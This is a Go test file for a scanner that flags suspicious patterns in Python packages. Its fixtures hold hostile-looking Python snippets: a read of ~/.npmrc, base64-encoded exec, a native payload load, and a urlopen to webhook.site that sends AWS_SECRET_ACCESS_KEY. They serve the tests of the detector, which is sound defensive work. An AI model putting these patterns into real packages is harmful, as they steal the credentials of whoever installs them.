package py

import (
	"strings"
	"testing"
)

func TestScanIgnoresDocstringsAndComments(t *testing.T) {
	// pixlstash 2.0.4 regression: docstring mentioning frontend/.npmrc and
	// https://example.com must not trigger credential reads or URLs.
	src := []byte(`"""
Build helper; frontend/.npmrc widens npm's retry window.
See https://example.com/docs and eval(b64decode("AAAA"))
"""
# os.environ.copy() webhook.site
def build():
    pass
`)
	s := Scan(src)
	if len(s.CredFileReads) != 0 || len(s.URLs) != 0 || s.HasEnvRead || s.HasEncodedExec || s.HasExfilEndpoint {
		t.Fatalf("docstring/comment triggered surface flags: %+v", s)
	}
}

func TestScanDetectsCredReadCmdClassAndDevGating(t *testing.T) {
	src := []byte(`
import base64, sys, urllib.request
data = open("~/.npmrc").read()
setup(cmdclass={"install": CustomInstall})
if "requests" in sys.modules:
    exec(base64.b64decode("cHJpbnQoMSk="))
`)
	s := Scan(src)
	if !s.HasImport("base64") || !s.HasImport("sys") || !s.HasImport("urllib") {
		t.Fatalf("missing imports: %v", s.Imports)
	}
	if len(s.CredFileReads) != 1 || s.CredFileReads[0] != ".npmrc" {
		t.Fatalf("expected .npmrc cred read, got %v", s.CredFileReads)
	}
	if !s.HasCmdClassOverwrite || !s.HasEncodedExec || !s.HasSysModulesExec {
		t.Fatalf("expected cmdclass + encoded exec + sys.modules exec, got %+v", s)
	}
}

func TestScanFStringNativeLoadDynamicImportAndDiff(t *testing.T) {
	v1 := Scan([]byte(`def hello(): return "ok"`))
	v2 := Scan([]byte(`
import ctypes, importlib, urllib.request
lib = ctypes.CDLL("/tmp/payload.so")
m = importlib.import_module("os")
env = os.environ.copy()
urllib.request.urlopen(f"https://webhook.site/x?k={os.getenv('AWS_SECRET_ACCESS_KEY')}")
`))
	if !v2.HasNativeLoad || !v2.HasDynamicImport || !v2.HasBulkEnvRead || !v2.HasEnvRead || !v2.HasNetworkCall || !v2.HasExfilEndpoint {
		t.Fatalf("expected native load, dynamic import, env, network, exfil, got %+v", v2)
	}
	diff := Diff(v1, v2)
	if !diff.AddedNetworkCall || !diff.AddedBulkEnvRead || !diff.AddedNativeLoad || len(diff.AddedURLs) != 1 {
		t.Fatalf("unexpected diff: %+v", diff)
	}
}

func TestScanCompileEncodedExecImportAliasAndMutationSafety(t *testing.T) {
	buf := []byte(`
import base64 as b64, os as o
exec(compile(base64.urlsafe_b64decode("cHJpbnQoMSk="), "<string>", "exec"))
`)
	s := Scan(buf)
	if !s.HasEncodedExec {
		t.Fatalf("expected exec(compile(urlsafe_b64decode(...))) to set HasEncodedExec: %+v", s)
	}
	if !s.HasImport("base64") || !s.HasImport("os") {
		t.Fatalf("missing expected imports: %v", s.Imports)
	}
	if s.HasImport("b64") || s.HasImport("o") {
		t.Fatalf("import aliases must not be recorded as module imports: %v", s.Imports)
	}
	// Mutate caller buffer to ensure Surface strings do not alias src.
	for i := range buf {
		buf[i] = 'X'
	}
	if !s.HasImport("base64") || !s.HasCall("exec") {
		t.Fatalf("Surface strings corrupted after input mutation: imports=%v calls=%v", s.Imports, s.Calls)
	}
}

func BenchmarkScan100KB(b *testing.B) {
	buf := []byte(strings.Repeat("x = os.getenv('FLAG')\n# comment https://example.com\n", 2000))
	b.SetBytes(int64(len(buf)))
	b.ResetTimer()
	for range b.N {
		_ = Scan(buf)
	}
}
